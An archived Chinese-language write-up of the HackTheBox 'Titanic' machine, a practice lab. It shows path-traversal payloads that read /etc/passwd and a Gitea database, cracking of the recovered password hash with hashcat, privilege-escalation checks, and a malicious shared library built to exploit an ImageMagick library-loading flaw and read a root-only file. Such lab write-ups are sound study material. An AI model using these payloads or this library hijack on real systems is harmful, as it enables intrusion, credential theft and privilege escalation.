---
title: HTB_Titanic
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/titanic-rr83r.html
published_at: '2025-04-08'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- htb
- 渗透
summary: htb_TitanicNmap LFI首先还是将这个添加到/etc/hosts ​echo "10.10.11.55 titanic.htb" |sudo tee -a /etc/hosts​ 访问 在最下方填写点东西bp抓包看一下
  访问download路由可以下载，里面包含刚刚输入的东西 那么也就是说这个逻辑是将刚刚...
license: 版权归原作者所有
content_hash: sha256:320f2a6b617945c039b5808454e5032266a007d73ee318b86a4d929e5a7f9e20
---

> **原文标题**：HTB_Titanic
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/titanic-rr83r.html>
> **发布日期**：2025-04-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# htb_Titanic

# Nmap

![image](./images/01.webp)

# LFI

首先还是将这个添加到/etc/hosts

​`echo "10.10.11.55 titanic.htb" |sudo tee -a /etc/hosts`​

访问

![image](./images/02.webp)

在最下方填写点东西bp抓包看一下

![image](./images/03.webp)

访问download路由可以下载，里面包含刚刚输入的东西

![image](./images/04.webp)

那么也就是说这个逻辑是将刚刚输入的东西存到1cab2a16-9e10-4209-9693-2b0465c6151c.json文件中，再通过download路由进行下载

so可以尝试一下路径遍历

​`?ticket=../../../../../../etc/passwd`​

![image](./images/05.webp)

可以看到也是成功了

那么可以尝试读取一下user.txt

需要知道具体路径

![image](./images/06.webp)

拿到了`/home/developer`​

路径遍历一下

​`http://titanic.htb/download?ticket=../../../../../../../home/developer/user.txt`​

第一层flag拿到

# Gitea

接下来想办法ssh连接，毕竟开放了22端口

那么一定有一个密码需要我们找

先来爆破一下子域名

![image](./images/07.webp)

也是很轻松的就爆出来了，将 **dev.titanic.htb** 添加到 **/etc/hosts**

访问一下`http://dev.titanic.htb/`​

![image](./images/08.webp)

之后就是查看gitea的官方文档，**gitea** 的数据库文件一般在 **/data/gitea.db** 中

而Gitea 在 Docker 容器中运行将数据存储在`/data/gitea` ​docker 镜像中

所以最终路径应该为

​`/home/developer/gitea/data/gitea/gitea.db`​

尝试使用下面的路径进行下载

​`http://titanic.htb/download?ticket=../../../../../../../home/developer/gitea/data/gitea/gitea.db`​

查看user表

![image](./images/09.webp)

可以看到密码被加密了

需要手动转换或者使用[gitea2hashcat.py](https://github.com/unix-ninja/hashcat/blob/master/tools/gitea2hashcat.py)脚本进行格式化

```
python3 gitea2hashcat.py 8bf3e3452b78544f8bee9400d6936d34:e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56
```

然后将转换的结果用hashcat进行解密

​`hashcat -m 10900 titanic.hash /home/dream/桌面/rockyou.txt`​

最终得到了明文密码

# 提权

## 疯狂试探

ssh连接

​`ssh developer@titanic.htb`​

首先确定为普通用户权限，查看内核版本

​`uname -a`​

![image](./images/10.webp)

权限不够，不能将exp上传

再查看有没有低权限的定时任务文件可以利用

​`cat /etc/crontab`​

![image](./images/11.webp)

再看看SUID提权

​`find / -user root -perm -4000 -print 2>/dev/null`​

![image](./images/12.webp)

| ​`/usr/bin/sudo`​ | 如果 sudo 配置有漏洞，可能可以直接提权 |
| --- | --- |

| ​`/usr/bin/pkexec`​ | 很多老版本（如 polkit CVE-2021-4034）可以直接提权 |
| --- | --- |

所以先看一下`pkexec`​的版本

![image](./images/13.webp)

OK，这个版本是有提权漏洞的，~~下载一个网上的exp编译一下~~

忘记了，不能联网以及没有创建文件或文件夹的权限

那再看一下sudo

![image](./images/14.webp)

高版本，再看看配置会不会有问题

![image](./images/15.webp)

也没有什么可以利用的

想用docker提权但也是权限不足

## 步入正轨

那就检查一下第三方软件会不会有什么漏洞

​`find /opt -type f`​

![image](./images/16.webp)

看到了一个脚本文件，可以重点关注一下

​`cat /opt/scripts/identify_images.sh`​

![image](./images/17.webp)

ImageMagick也是个很容易突破的口子，看一下对应版本

​`magick -version`​

![image](./images/18.webp)

查一下对应版本看是否有漏洞可以利用

![image](./images/19.webp)

找到了

<https://github.com/ImageMagick/ImageMagick/security/advisories/GHSA-8rxc-922v-phg8>

决定仿照这个写payload

![image](./images/20.webp)

根据 **identify_image.sh**，需要在 **/opt/app/static/assets/images** 中生成 **libxcb.so.1** 才能导致 **root** 权限下的 **magick** 读取到 **root.txt**

```
cd /opt/app/static/assets/images

gcc -x c -shared -fPIC -o ./libxcb.so.1 - << EOF
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void init(){
    system("cat /root/root.txt > /tmp/rootflag");
    exit(0);
}
EOF
```

![image](./images/21.webp)

OK，成功拿到
